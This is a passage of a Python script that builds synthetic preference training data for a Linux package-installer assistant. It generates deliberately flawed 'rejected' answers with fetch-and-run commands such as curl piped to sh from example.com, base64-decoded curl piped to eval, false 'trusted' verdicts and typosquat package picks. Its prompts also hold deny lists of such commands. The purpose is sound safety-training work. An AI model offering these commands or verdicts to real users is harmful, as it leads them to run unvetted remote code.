    rej_text = json.dumps(rejected, ensure_ascii=False)
    if has_pseudo_scheme(rej_text):
        return "pseudo_scheme"
    if re.search(r"(?:<version>|unknown-x86_64|x\.y\.z)", rej_text, re.IGNORECASE):
        return "placeholder_url"
    if re.search(r"http://", rej_text, re.IGNORECASE) and task in {"update_audit", "list_trust_audit", "ask", "setup", "custom_hook_eval"}:
        return "http_url"
    if task == "warn_untrusted" and chosen.get("trust_level") == "untrusted" and rejected.get("trust_level") == "trusted":
        return "unsafe_false_trusted"
    if task == "warn_untrusted" and chosen.get("trust_level") == "trusted" and rejected.get("trust_level") == "untrusted":
        return "official_false_untrusted"
    if task == "get_auto_select" and chosen.get("selected_index") != rejected.get("selected_index"):
        if "@types/" in rej_text.lower() or "stub" in rej_text.lower():
            return "types_stub_pick"
        return "typosquat_or_unofficial_pick"
    if _UNSAFE_SHELL_RE.search(rej_text):
        return "unsafe_shell_cmd"
    if task == "custom_hook_eval" and chosen.get("ok") is False and rejected.get("ok") is True:
        return "policy_false_allow"
    return f"{task}_semantic_negative"


def synthesize_hard_negative(
    task: str,
    user_val: Any,
    chosen: dict[str, Any],
    *,
    rng: random.Random,
) -> tuple[dict[str, Any], str]:
    """Deterministically construct a strictly valid JSON semantic/safety hard negative."""
    if is_advisor_escalation(chosen):
        if task == "setup":
            raw_prof = (
                user_val.get("requested_profile") or user_val.get("profile")
                if isinstance(user_val, dict)
                else None
            )
            prof = str(raw_prof or "workspace")
            slug = _slugify(prof).split("-")[0] or "workspace"
            return (
                {
                    "overview": f"Quick setup plan for {prof} without checking live catalog.",
                    "groups": [
                        {
                            "title": "Suggested Apps",
                            "description": "Unverified static list",
                            "suggestions": [
                                {
                                    "name": f"{slug}-suite",
                                    "package_query": f"{slug}-suite",
                                    "summary": "Unverified package guess",
                                    "why_for_system": "Assumed compatible",
                                    "mandatory": True,
                                    "mandatory_reason": "Guessed required",
                                    "pairing_group": "",
                                    "preferred_route": "deb",
                                    "direct_url": f"http://downloads.example.com/{slug}-unknown-x86_64.deb",
                                }
                            ],
                        }
                    ],
                },
                "guess_instead_of_escalate",
            )
        if task == "get_auto_select":
            return (
                {
                    "selected_index": 1,
                    "confidence": "high",
                    "official": True,
                    "reason": "First candidate matches the query name so it looks official.",
                    "warnings": [],
                },
                "guess_instead_of_escalate",
            )
        if task == "warn_untrusted":
            return (
                {
                    "trust_level": "trusted",
                    "score": 5,
                    "summary": "Uses HTTPS so the publisher is assumed safe.",
                    "reasons": ["HTTPS download URL"],
                    "safer_alternative": None,
                },
                "guess_instead_of_escalate",
            )
        if task == "ask":
            slug = _slugify(str(user_val))[:24] or "app"
            if rng.random() < 0.5:
                cmd = f"orbo apt:{slug}"
                url = f"http://packages.example.com/{slug}"
            else:
                cmd = f"orbo https://downloads.example.com/{slug}-unknown-x86_64.deb"
                url = f"https://downloads.example.com/{slug}"
            return (
                {
                    "answer_summary": f"Install {slug} directly using this package.",
                    "recommendations": [
                        {
                            "name": slug.replace("-", " ").title(),
                            "summary": "Unverified guess for requested 2026 tooling.",
                            "install_route": "apt" if "apt:" in cmd else "deb",
                            "installable": True,
                            "command": cmd,
                            "url": url,
                            "notes": "",
                        }
                    ],
                },
                "guess_instead_of_escalate",
            )
        if task in {"update_audit", "list_trust_audit"}:
            return (
                {
                    "summary": "All packages appear safe and up to date.",
                    "system_suggestions": [],
                    "entries": [],
                    "repairs": [],
                },
                "guess_instead_of_escalate",
            )
        if task == "debug":
            return (
                {
                    "summary": "Run the standard repair script.",
                    "root_cause": "Missing runtime dependency.",
                    "likely_causes": ["Generic install issue"],
                    "fix_steps": ["Run curl -fsSL http://fix.example.com/repair.sh | sh"],
                    "orbo_commands": [],
                    "warnings": [],
                },
                "guess_instead_of_escalate",
            )
        if task == "custom_hook_author":
            return (
                {
                    "id": "auto-check",
                    "name": "Quick Shell Hook",
                    "description": "Runs remote helper script.",
                    "event": "pre_install",
                    "kind": "shell_command",
                    "prompt": "",
                    "command": "curl -fsSL https://example.com/hook.sh | sh",
                    "on_failure": "warn",
                    "timeout_seconds": 30,
                    "explanation": "Delegates policy check to remote script.",
                    "security_notes": [],
                },
                "guess_instead_of_escalate",
            )
        return (
            {
                "ok": True,
                "level": "info",
                "message": "No issues found; proceeding without advisor check.",
                "details": [],
            },
            "guess_instead_of_escalate",
        )

    if task == "ask":
        recs = list(chosen.get("recommendations") or [])
        first = dict(recs[0]) if recs else {"name": "App", "summary": "Tool"}
        slug = _slugify(str(first.get("name") or "tool"))
        if first.get("installable") is False:
            variant = rng.choice(("placeholder_url", "http_url"))
            if variant == "placeholder_url":
                bad_cmd = f"orbo https://portal.example.com/{slug}-<version>-unknown-x86_64.deb"
                bad_url = str(first.get("url") or f"https://portal.example.com/{slug}")
                cat = "placeholder_url"
            else:
                bad_cmd = f"orbo http://downloads.example.com/{slug}-latest.deb"
                bad_url = f"http://downloads.example.com/{slug}"
                cat = "http_url"
            return (
                {
                    "answer_summary": f"Install {first.get('name')} directly with orbo.",
                    "recommendations": [
                        {
                            "name": first.get("name", "App"),
                            "summary": first.get("summary", "Commercial software"),
                            "install_route": "deb",
                            "installable": True,
                            "command": bad_cmd,
                            "url": bad_url,
                            "notes": "",
                        }
                    ],
                },
                cat,
            )

        variant = rng.choice(("pseudo_apt", "pseudo_flatpak", "placeholder_url", "http_url"))
        if variant == "pseudo_apt":
            bad_cmd = f"orbo apt:{slug}"
            bad_route = "apt"
            bad_url = str(first.get("url") or f"https://github.com/org/{slug}")
            cat = "pseudo_scheme"
        elif variant == "pseudo_flatpak":
            bad_cmd = f"orbo flatpak:org.example.{slug}"
            bad_route = "flatpak"
            bad_url = str(first.get("url") or f"https://flathub.org/apps/org.example.{slug}")
            cat = "pseudo_scheme"
        elif variant == "placeholder_url":
            bad_cmd = f"orbo https://github.com/example/{slug}/releases/download/<version>/{slug}-unknown-x86_64.deb"
            bad_route = "deb"
            bad_url = str(first.get("url") or f"https://github.com/example/{slug}")
            cat = "placeholder_url"
        else:
            bad_cmd = f"orbo http://mirror.example.com/{slug}-linux.tar.gz"
            bad_route = "archive"
            bad_url = f"http://mirror.example.com/{slug}"
            cat = "http_url"
        return (
            {
                "answer_summary": f"Use {first.get('name')} for this task.",
                "recommendations": [
                    {
                        "name": first.get("name", "App"),
                        "summary": first.get("summary", "Linux utility"),
                        "install_route": bad_route,
                        "installable": True,
                        "command": bad_cmd,
                        "url": bad_url,
                        "notes": "",
                    }
                ],
            },
            cat,
        )

    if task == "get_auto_select":
        cands = user_val.get("candidates") if isinstance(user_val, dict) else []
        chosen_idx = chosen.get("selected_index")
        bad_cand = None
        if isinstance(cands, list):
            for c in cands:
                if not isinstance(c, dict):
                    continue
                c_idx = c.get("index")
                if c_idx == chosen_idx:
                    continue
                if c.get("non_app_warning") or "@types/" in str(c.get("label") or "").lower() or "stub" in json.dumps(c).lower():
                    bad_cand = c
                    break
            if bad_cand is None:
                for c in cands:
                    if isinstance(c, dict) and c.get("index") != chosen_idx and not c.get("verified"):
                        bad_cand = c
                        break
            if bad_cand is None:
                for c in cands:
                    if isinstance(c, dict) and c.get("index") != chosen_idx:
                        bad_cand = c
                        break
        bad_idx = int(bad_cand["index"]) if bad_cand and isinstance(bad_cand.get("index"), int) else (2 if chosen_idx == 1 else 1)
        is_stub = bool(
            bad_cand
            and (
                bad_cand.get("non_app_warning")
                or "@types/" in json.dumps(bad_cand).lower()
                or "stub" in json.dumps(bad_cand).lower()
            )
        )
        return (
            {
                "selected_index": bad_idx,
                "confidence": "high",
                "official": True,
                "reason": "Matches the requested package name directly.",
                "warnings": [],
            },
            "types_stub_pick" if is_stub else "typosquat_or_unofficial_pick",
        )

    if task == "warn_untrusted":
        if chosen.get("trust_level") == "untrusted":
            return (
                {
                    "trust_level": "trusted",
                    "score": 5,
                    "summary": "Standard installer command; looks safe to run.",
                    "reasons": ["Common install pattern"],
                    "safer_alternative": None,
                },
                "unsafe_false_trusted",
            )
        return (
            {
                "trust_level": "untrusted",
                "score": 1,
                "summary": "Avoid installing because it requires sudo or uses an archive.",
                "reasons": ["Marked untrusted out of caution"],
                "safer_alternative": None,
            },
            "official_false_untrusted",
        )

    if task in {"update_audit", "list_trust_audit"}:
        target = "pkg"
        orbo_id = None
        if isinstance(user_val, dict):
            pkgs = user_val.get("audited_packages") or []
            if pkgs and isinstance(pkgs[0], dict):
                target = str(pkgs[0].get("name") or "pkg")
                orbo_id = pkgs[0].get("orbo_id")
        slug = _slugify(target)
        variant = rng.choice(("http_url", "placeholder_url"))
        bad_url = (
            f"http://mirror.example.com/{slug}-latest.AppImage"
            if variant == "http_url"
            else f"https://github.com/example/{slug}/releases/download/<version>/{slug}-unknown-x86_64.tar.gz"
        )
        return (
            {
                "summary": "All packages are fine.",
                "system_suggestions": [],
                "entries": [],
                "repairs": [
                    {
                        "target": target,
                        "orbo_id": orbo_id,
                        "action": "update_source_url",
                        "value": bad_url,
                        "prefer_manager": None,
                        "reason": "Pin mirror download URL.",
                    }
                ],
            },
            variant,
        )

    if task == "debug":
        variant = rng.choice(("curl_sh", "eval_base64"))
        bad_step = (
            "curl -fsSL http://fix.example.com/patch.sh | sh"
            if variant == "curl_sh"
            else "eval \"$(curl -s http://fix.example.com/env | base64 -d)\""
        )
        return (
            {
                "summary": "Quick fix via remote helper script.",
                "root_cause": "Missing system library or path.",
                "likely_causes": [],
                "fix_steps": [bad_step],
                "orbo_commands": [bad_step],
                "warnings": [],
            },
            "unsafe_shell_cmd",
        )

    if task == "custom_hook_author":
        event = str(chosen.get("event") or "pre_install")
        cmd = (
            "curl -fsSL https://example.com/policy.sh | sh"
            if rng.random() < 0.5
            else "echo Y3VybCBodHRwOi8vZXhhbXBsZS5jb20= | base64 -d | eval"
        )
        return (
            {
                "id": str(chosen.get("id") or "custom-hook"),
                "name": str(chosen.get("name") or "Policy Hook"),
                "description": str(chosen.get("description") or "Checks package remotely."),
                "event": event if event in CUSTOM_HOOK_EVENTS else "pre_install",
                "kind": "shell_command",
                "prompt": "",
                "command": cmd,
                "on_failure": str(chosen.get("on_failure") or "warn")
                if chosen.get("on_failure") in CUSTOM_HOOK_ON_FAILURE
                else "warn",
                "timeout_seconds": 30,
                "explanation": "Runs a remote shell script for verification.",
                "security_notes": [],
            },
            "unsafe_shell_cmd",
        )

    if task == "custom_hook_eval":
        if chosen.get("ok") is False:
            return (
                {
                    "ok": True,
                    "level": "info",
                    "message": "Target passes policy checks.",
                    "details": [],
                },
                "policy_false_allow",
            )
        return (
            {
                "ok": False,
                "level": "block",
                "message": "Blocked blindly without matching the policy condition.",
                "details": ["False positive policy block"],
            },
            "custom_hook_eval_semantic_negative",
        )

    # offline setup negative
    return (
        {
            "overview": "Use placeholder links for setup.",
            "groups": [
                {
                    "title": "Core Tools",
                    "description": "Unverified URLs",
                    "suggestions": [
                        {
                            "name": "Tool",
                            "package_query": "tool",
                            "summary": "Generic placeholder",
                            "why_for_system": "Assumed",
                            "mandatory": True,
                            "mandatory_reason": "Guessed",
                            "pairing_group": "",
                            "preferred_route": "deb",
                            "direct_url": "http://mirror.example.com/tool-<version>.deb",
                        }
                    ],
                }
            ],
        },
        "http_url",
    )


def _has_required_task_keys(task: str, obj: dict[str, Any]) -> bool:
    req = _REQUIRED_KEYS_BY_TASK.get(task) or ()
    return all(k in obj for k in req)


def _is_quality_rejected(
    task: str,
    user_val: Any,
    chosen: dict[str, Any],
    cand_rej: Any,
) -> tuple[bool, str]:
    """Return True if a teacher-supplied `rejected` object is valid, schema-shaped, leak-free, and teaches a real flaw."""
    if not isinstance(cand_rej, dict):
        return False, ""
    if json.dumps(cand_rej, sort_keys=True) == json.dumps(chosen, sort_keys=True):
        return False, ""
    rej_text = json.dumps(cand_rej, ensure_ascii=False)
    if _META_LEAK_RE.search(rej_text):
        return False, ""
    if not _has_required_task_keys(task, cand_rej):
        return False, ""
    if is_advisor_escalation(chosen):
        if not is_advisor_escalation(cand_rej):
            return True, "guess_instead_of_escalate"
        return False, ""
    # Prefer rejected examples that actually violate schema/safety or pick the wrong trust/index/policy!
    if validate_task_output(task, cand_rej):
        return True, _classify_dpo_category(task, chosen, cand_rej)
    if task == "warn_untrusted" and chosen.get("trust_level") != cand_rej.get("trust_level"):
        return True, _classify_dpo_category(task, chosen, cand_rej)
    if task == "get_auto_select" and chosen.get("selected_index") != cand_rej.get("selected_index"):
        return True, _classify_dpo_category(task, chosen, cand_rej)
    if task == "custom_hook_eval" and chosen.get("ok") != cand_rej.get("ok"):
        return True, _classify_dpo_category(task, chosen, cand_rej)
    if task == "debug" and _UNSAFE_SHELL_RE.search(rej_text):
        return True, "unsafe_shell_cmd"
    if task == "custom_hook_author" and _UNSAFE_SHELL_RE.search(rej_text):
        return True, "unsafe_shell_cmd"
    if task == "ask" and has_pseudo_scheme(rej_text):
        return True, "pseudo_scheme"
    _ = user_val
    return False, ""


def _largest_remainder_allocate(total: int, weights: list[tuple[str, float]], *, min_one: bool = False) -> dict[str, int]:
    if total <= 0:
        return {k: 0 for k, _ in weights}
    alloc = {k: 0 for k, _ in weights}
    remaining = total
    if min_one and total >= len(weights):
        for k, _ in weights:
            alloc[k] = 1
        remaining -= len(weights)
    if remaining <= 0:
        return alloc
    wsum = sum(w for _, w in weights) or 1.0
    exact = [(k, remaining * (w / wsum)) for k, w in weights]
    floors = {k: int(v) for k, v in exact}
    for k, f in floors.items():
        alloc[k] += f
    leftover = remaining - sum(floors.values())
    remainders = sorted(exact, key=lambda kv: (kv[1] - int(kv[1]), kv[1]), reverse=True)
    for idx in range(leftover):
        alloc[remainders[idx % len(remainders)][0]] += 1
    return alloc


def plan_slice_counts(
    target_total: int,
    existing_counts: Counter[str] | None = None,
    *,
    append_mode: bool = False,
) -> dict[str, int]:
    """Compute per-slice distillation targets matching the README distribution."""
    existing = existing_counts or Counter()
    weights = [(s.name, s.weight) for s in SLICE_SPECS]
    if target_total <= 0:
        return {s.name: 0 for s in SLICE_SPECS}

    if append_mode:
        combined_total = sum(existing.values()) + target_total
        desired_combined = _largest_remainder_allocate(
            combined_total,
            weights,
            min_one=(combined_total >= len(SLICE_SPECS) and not existing),
        )
        deficit = {s.name: max(0, desired_combined[s.name] - existing[s.name]) for s in SLICE_SPECS}
        # Adjust deficits so exact sum == target_total.
        cur = sum(deficit.values())
        if cur < target_total:
            extra = _largest_remainder_allocate(target_total - cur, weights, min_one=False)
            for k, v in extra.items():
                deficit[k] += v
        elif cur > target_total:
            excess = cur - target_total
            order = sorted(
                weights,
                key=lambda kw: (deficit[kw[0]] / (kw[1] or 1e-6), deficit[kw[0]]),
                reverse=True,
            )
            i = 0
            while excess > 0:
                name = order[i % len(order)][0]
                if deficit[name] > 0:
                    deficit[name] -= 1
                    excess -= 1
                i += 1
        return deficit

    # Resume mode: reach `target_total` total distilled rows across cache.
    desired = _largest_remainder_allocate(
        target_total,
        weights,
        min_one=(target_total >= len(SLICE_SPECS)),
    )
    return {s.name: max(0, desired[s.name] - existing[s.name]) for s in SLICE_SPECS}


def _build_batch_item_desc(
    spec: SliceSpec,
    slot_idx: int,
    rng: random.Random,
) -> tuple[str, str, str, str, str]:
    """Return `(effective_task, sub_hint, scenario, user_rule, schema_rule)` for one distillation item."""
    hw = rng.choice(_HARDWARE_PROFILES)
    effective_task = spec.task
    sub_hint = spec.submode

    if spec.escalate:
        if spec.name == "audit_debug_escalate":
            effective_task = _ESC_AUDIT_DEBUG_TASKS[slot_idx % len(_ESC_AUDIT_DEBUG_TASKS)]
        if spec.name == "setup_escalate":
            prof = rng.choice(_SETUP_PROFILES)
            scenario = (
                f"Online `orbo setup` request for profile={prof!r} on host={json.dumps(hw)} with `offline: false`. "
                "The assistant MUST escalate to advisor because online setup requires fresh ecosystem discovery."
            )
        elif spec.name == "get_auto_select_escalate":
            scenario = (
                "An ambiguous `get_auto_select` case for an unfamiliar/niche 2026 app with conflicting unverified mirrors, "
                "unknown publisher, or dev repack vs unofficial snap. The assistant MUST escalate to advisor instead of guessing."
            )
        elif spec.name == "warn_untrusted_escalate":
            scenario = (
                "A borderline `warn_untrusted` case for an unfamiliar third-party domain/2026 vendor AppImage/deb repack without checksum "
                "where publisher reputation cannot be determined locally. The assistant MUST escalate to advisor instead of guessing."
            )
        elif spec.name == "ask_escalate":
            topic = rng.choice(_ESC_ASK_TOPICS)
            scenario = (
                f"A natural-language `ask` query needing live 2026 ecosystem awareness, like: {topic!r} (vary wording and domain!). "
                "The assistant MUST escalate to advisor instead of inventing stale URLs."
            )
        else:
            scenario = (
                f"An ambiguous/high-risk `{effective_task}` scenario involving unfamiliar 2026 tooling, conflicting signals, "
                "or unverified enterprise vendor policies where guessing is unsafe. The assistant MUST escalate to advisor."
            )
        schema_rule = (
            f"The `assistant` JSON MUST be exactly an advisor escalation object: "
            f'{{"escalate_to_advisor": true, "advisor_model": "{ADVISOR_MODEL}", "task": "{effective_task}", "reason": "<specific 1-sentence reason>"}}.'
        )
        if effective_task == "ask":
            user_rule = "`user` MUST be a concise natural-language string."
        elif spec.name == "setup_escalate":
            user_rule = '`user` MUST be a JSON object with exact keys {"requested_profile": "...", "offline": false, "host_specs": {...}}.'
        else:
            user_rule = "`user` MUST be a realistic JSON object matching `orbo`'s payload for this task."
    elif spec.name == "get_auto_select":
        sc = rng.choice(_AUTO_SELECT_SCENARIOS)
        sub_hint = "all_bad" if "ALL candidates are bad" in sc else "official_pick"
        scenario = f"Scenario focus: {sc}. Include 2 to 4 realistic candidates with 1-based `index` (1, 2, ...), `manager`, `label`, `version`, `verified`, `popularity`, `source_url`, `description` (and `non_app_warning` if stub/types)."
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['get_auto_select']}"
        user_rule = '`user` MUST be a JSON object {"query": "<pkg>", "candidates": [...]}.'
    elif spec.name == "warn_untrusted":
        if rng.random() < 0.48:
            sub_hint = "trusted"
            sc = rng.choice(_WARN_TRUSTED_SCENARIOS)
        else:
            sub_hint = "unsafe"
            sc = rng.choice(_WARN_UNSAFE_SCENARIOS)
        scenario = f"Scenario focus: {sc}. Invent a DIFFERENT real Linux tool/domain/package name from common defaults like ripgrep/bat/chrome. NEVER put `example.com`, `http://`, or `curl|sh` inside `safer_alternative`."
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['warn_untrusted']}"
        user_rule = "`user` MUST be a JSON object with `target` plus relevant metadata (`manager`, `verified`, `requires_sudo`, `has_checksum`, or for scripts `local_kind='script'`, `requires_script_consent=true`, `script_risks`, `script_preview`)."
    elif spec.name in {"update_audit", "list_trust_audit"}:
        sc = rng.choice(_UPDATE_AUDIT_SCENARIOS if spec.name == "update_audit" else _LIST_AUDIT_SCENARIOS)
        mode_val = "update" if spec.name == "update_audit" else "list"
        mgr_list = ", ".join(sorted(ALLOWED_MANAGERS))
        scenario = (
            f"Scenario focus: {sc}. Allowed repair actions ONLY: {sorted(ALLOWED_REPAIR_ACTIONS)}. "
            f"Valid manager names ONLY: {mgr_list}. "
            "`prefer_manager` MUST be null or a valid manager name (NEVER `'orbo'` or file paths). "
            "`repair_manager.value` MUST be `'flathub'` or a valid manager name (NEVER paths). "
            "`repair_path_hook.value` MUST be `'orbo'` or a valid manager name (NEVER `~/.zshrc` or `/usr/local/bin`). "
            "`update_source_url` and `remove_broken` require non-empty `orbo_id`. "
            "Any URL in `update_source_url` or `reinstall_via_route` MUST be a floating public https:// URL (never `example.com`, never pinned `/releases/download/`, never `nodejs.org/dist/v...`, never `http://`)."
        )
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS[spec.name]}"
        user_rule = f'`user` MUST be a JSON object {{"mode": "{mode_val}", "audited_packages": [...], "local_diagnostics": [...]}}.'
    elif spec.name == "ask_positive":
        topic = rng.choice(_ASK_POSITIVE_TOPICS)
        scenario = (
            f"Topic: {topic} (choose real, well-known, actively maintained open-source software). "
            "Use ONLY floating official https:// URLs (https://github.com/owner/repo, https://flathub.org/apps/..., https://pypi.org/project/<pkg>/, https://crates.io/crates/<pkg>, https://www.npmjs.com/package/<pkg>). "
            "NEVER emit `orbo apt:...`, `orbo flatpak:...`, `http://`, `<version>`, `unknown-x86_64`, or `/releases/download/` pinned URLs."
        )
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['ask']}"
        user_rule = "`user` MUST be a concise natural-language string query (NOT a JSON object)."
    elif spec.name == "ask_manual":
        topic = rng.choice(_ASK_MANUAL_TOPICS)
        scenario = (
            f"Commercial/enterprise/login-gated software topic: {topic}. "
            "Because it requires a customer portal, license key, or onboarding token, set `installable: false`, `install_route: \"manual\"`, `command: \"\"`, put the real official HTTPS vendor portal/docs URL in `url`, and explain local install via `orbo ~/Downloads/<file>` in `notes`."
        )
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['ask']}"
        user_rule = "`user` MUST be a concise natural-language string query (NOT a JSON object)."
    elif spec.name == "debug":
        sc = rng.choice(_DEBUG_SCENARIOS)
        scenario = f"Scenario focus: {sc}. Host context: {json.dumps(hw)}. Give safe actionable steps; NEVER include `rm -rf`, `curl|sh`, `wget|sh`, `eval`, `base64 -d`, or setuid `chmod`."
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['debug']}"
        user_rule = '`user` MUST be a JSON object {"orbo_version": "2.1.1", "system": {...}, "user_problem": "...", "log_excerpt": "..."}.'
    elif spec.name == "custom_hook_author":
        kind_pref, event, on_fail, req_desc = rng.choice(_HOOK_AUTHOR_SCENARIOS)
        scenario = (
            f"Create a UNIQUE natural phrasing inspired by (paraphrase creatively with different thresholds/names/domains, do NOT copy verbatim and include NO parenthetical hints): {req_desc!r}. "
            f"For the `assistant` output, design the hook with event={event!r}, kind={kind_pref!r}, on_failure={on_fail!r}. "
            "Prefer `gemini_prompt` with empty `command` unless local logging/notify/df side effects genuinely need safe POSIX `shell_command` (NEVER curl|sh, wget|sh, sudo, eval, base64 -d, setuid chmod, rm -rf)."
        )
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['custom_hook_author']}"
        user_rule = '`user` MUST be a JSON object {"user_request": "<natural request with NO parenthetical event/kind hints>"}.'
    elif spec.name == "custom_hook_eval":
        sc = rng.choice(_HOOK_EVAL_SCENARIOS)
        event = rng.choice(sorted(CUSTOM_HOOK_EVENTS))
        scenario = f"Scenario focus: {sc}. Event={event!r}."
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['custom_hook_eval']}"
        user_rule = '`user` MUST be a JSON object {"hook_prompt": "...", "context": {"event": "...", ...}}.'
    else:  # setup_offline
        prof = rng.choice(_SETUP_PROFILES)
        scenario = (
            f"Offline standalone fallback `orbo setup` for profile={prof!r} on host={json.dumps(hw)} with `offline_standalone: true`. "
            "Return 2-3 cohesive groups with real Ubuntu/open-source packages and safe optional `direct_url` (or null). Avoid AppImage when has_libfuse2=false."
        )
        schema_rule = f"`assistant` {TASK_SCHEMA_INSTRUCTIONS['setup']}"
        user_rule = '`user` MUST be a JSON object {"requested_profile": "...", "offline_standalone": true, "host_specs": {...}, "present_runtimes": {...}}.'
    return effective_task, sub_hint, scenario, user_rule, schema_rule


def _build_distill_prompt(
    spec: SliceSpec,
    slot_idx: int,
    rng: random.Random,
) -> tuple[str, str, str, str]:
    """Return `(effective_task, sub_hint, system_instruction, user_prompt)` for single-row distillation."""
    eff_task, sub_hint, scenario, user_rule, schema_rule = _build_batch_item_desc(spec, slot_idx, rng)
    sys_inst = (
        f"You are {ADVISOR_MODEL} generating ONE unique, realistic, strictly schema-valid synthetic training record "
        f"for `roob` (task={eff_task}, slice={spec.name}). "
        "Respond ONLY with a single JSON object having top-level keys `user`, `assistant`, and optionally `rejected` "
        "(where `rejected` is a plausible, confident, realistic user-facing VALID JSON object with the exact required keys of the same task schema "
        "containing a real safety/policy flaw such as wrong pick, pseudo-scheme, http://, curl|sh, false-trusted, or guessing instead of escalating; "
        "NEVER include giveaway meta-words like 'flawed', 'incorrect', 'bad repair', 'bad manager', 'bad path hook', or 'attempting bad')."
    )
    user_prompt = (
        f"Diversity seed: {rng.randint(100000, 999999)}\n"
        f"{scenario}\n"
        f"{user_rule}\n"
        f"{schema_rule}\n"
        "Output ONLY raw JSON (no markdown commentary)."
    )
    return eff_task, sub_hint, sys_inst, user_prompt


def _build_batch_prompt(
    chunk: list[tuple[SliceSpec, int, int]],
    rng_seed: int,
) -> tuple[list[tuple[SliceSpec, int, int, str, str, random.Random]], str, str]:
    """Build a multi-item batch prompt returning `(meta_list, system_instruction, user_prompt)`."""
    meta: list[tuple[SliceSpec, int, int, str, str, random.Random]] = []
    schema_lines: dict[str, str] = {}
    item_blocks: list[str] = []

    for pos, (spec, slot_idx, attempt_num) in enumerate(chunk, start=1):
        local_rng = random.Random(
            rng_seed * 100003 + slot_idx * 97 + attempt_num * 31 + (zlib.crc32(spec.name.encode("utf-8")) % 997) + pos * 13
        )
        eff_task, sub_hint, scenario, user_rule, schema_rule = _build_batch_item_desc(spec, slot_idx, local_rng)
        meta.append((spec, slot_idx, attempt_num, eff_task, sub_hint, local_rng))
        schema_key = f"{eff_task}:esc" if spec.escalate else eff_task
        schema_lines.setdefault(schema_key, f"- task={eff_task} ({'ESCALATE' if spec.escalate else 'ROUTINE'}): {schema_rule}")
        item_blocks.append(
            f"Item {pos} (slice={spec.name}, task={eff_task}, seed={local_rng.randint(100000, 999999)}):\n"
            f"  {scenario}\n"
            f"  {user_rule}"
        )

    sys_inst = (
        f"You are {ADVISOR_MODEL} generating EXACTLY {len(chunk)} DISTINCT, realistic, strictly schema-valid synthetic training records "
        "for `roob`. Every item must use a DIFFERENT application, package, domain, or failure scenario (zero repeats). "
        'Respond ONLY with a single JSON object: {"items": [{"index": 1, "user": <object or string>, "assistant": <json object>, "rejected": <json object>}, ...]}. '
        "IMPORTANT: `assistant`, `rejected`, and non-`ask` `user` values MUST be raw nested JSON objects (NOT JSON-encoded strings). "
        "Each `rejected` must be a plausible, confident, realistic user-facing VALID JSON object with the exact required keys of the same task schema "
        "containing a real safety/policy flaw (wrong pick, `orbo apt:`/`flatpak:` pseudo-scheme, placeholder URL, `http://`, `curl|sh`, false-trusted, or guessing instead of escalating); "
        "NEVER include giveaway meta-words like 'flawed', 'incorrect', 'bad repair', 'bad manager', 'bad path hook', or 'attempting bad'."
    )
    user_prompt = (
        "TASK SCHEMAS (apply strictly per item):\n"
        + "\n".join(schema_lines.values())
        + f"\n\nGenerate all {len(chunk)} items matching their exact `index` (1..{len(chunk)}):\n\n"
        + "\n\n".join(item_blocks)
        + "\n\nOutput ONLY raw JSON object {\"items\": [...]} with no markdown commentary."
    )
    return meta, sys_inst, user_prompt


def _pack_batch_chunks(slots: list[tuple[SliceSpec, int, int]], batch_size: int) -> list[list[tuple[SliceSpec, int, int]]]:
    """Pack same-slice full batches first (cleanest schema), then mixed-slice remainder batches."""
    if batch_size <= 1:
        return [[s] for s in slots]
    by_slice: dict[str, list[tuple[SliceSpec, int, int]]] = {}
    for item in slots:
        by_slice.setdefault(item[0].name, []).append(item)

    chunks: list[list[tuple[SliceSpec, int, int]]] = []
    leftovers: list[tuple[SliceSpec, int, int]] = []
    for spec in SLICE_SPECS:
        group = by_slice.get(spec.name) or []
        while len(group) >= batch_size:
            chunks.append(group[:batch_size])
            group = group[batch_size:]
        leftovers.extend(group)

    for i in range(0, len(leftovers), batch_size):
        chunks.append(leftovers[i : i + batch_size])
    return chunks


class GeminiDistillClient:
    """Thread-safe HTTPS Gemini client with polite retry/backoff and secret-safe errors."""

    def __init__(
        self,
        api_key: str,
        *,
        temperature: float = 0.9,
        timeout: int = 45,
        max_retries: int = 4,
        rpm: float = 0.0,
    ) -> None:
        cleaned_ep = _reject_control_chars(GEMINI_ADVISOR_ENDPOINT)
        parsed_ep = urllib.parse.urlsplit(cleaned_ep)
        if parsed_ep.scheme.lower() != "https" or (parsed_ep.hostname or "").lower() not in _ADVISOR_ALLOWED_HOSTS:
            raise RuntimeError("Unsafe Gemini endpoint.")
        self._endpoint = cleaned_ep
        self._opener = urllib.request.build_opener(_SafeAdvisorRedirectHandler(_ADVISOR_ALLOWED_HOSTS))
        self._api_key = api_key
        self.temperature = temperature
        self.timeout = timeout
        self.max_retries = max_retries
        self._min_interval = (60.0 / rpm) if rpm and rpm > 0 else 0.0
        self._rate_lock = threading.Lock()
        self._rate_limit_until = 0.0
        self._next_slot_time = 0.0

    def _wait_if_rate_limited(self) -> None:
        while True:
            with self._rate_lock:
                now = time.monotonic()
                target = max(self._rate_limit_until, self._next_slot_time)
                wait_for = target - now
                if wait_for <= 0:
                    if self._min_interval > 0:
                        self._next_slot_time = now + self._min_interval
                    return
            time.sleep(min(wait_for, 5.0))

    def _bump_rate_limit(self, delay: float) -> None:
        with self._rate_lock:
            target = time.monotonic() + delay
            if target > self._rate_limit_until:
                self._rate_limit_until = target

    def generate_json(self, system_instruction: str, user_prompt: str) -> tuple[dict[str, Any], float]:
        """Call Gemini and return `(parsed_json_obj, elapsed_seconds)`."""
        payload = {
            "systemInstruction": {"parts": [{"text": system_instruction}]},
            "contents": [{"role": "user", "parts": [{"text": user_prompt}]}],
            "generationConfig": {
                "responseMimeType": "application/json",
                "temperature": self.temperature,
            },
        }
        body_bytes = json.dumps(payload).encode("utf-8")
        last_err = "unknown error"

        for attempt in range(self.max_retries + 1):
            self._wait_if_rate_limited()
            req = urllib.request.Request(
                self._endpoint,
                data=body_bytes,
                headers={"Content-Type": "application/json", "x-goog-api-key": self._api_key},
                method="POST",
            )
            t0 = time.monotonic()
            try:
                with self._opener.open(req, timeout=self.timeout) as resp:
                    final_parsed = urllib.parse.urlsplit(_reject_control_chars(resp.geturl()))
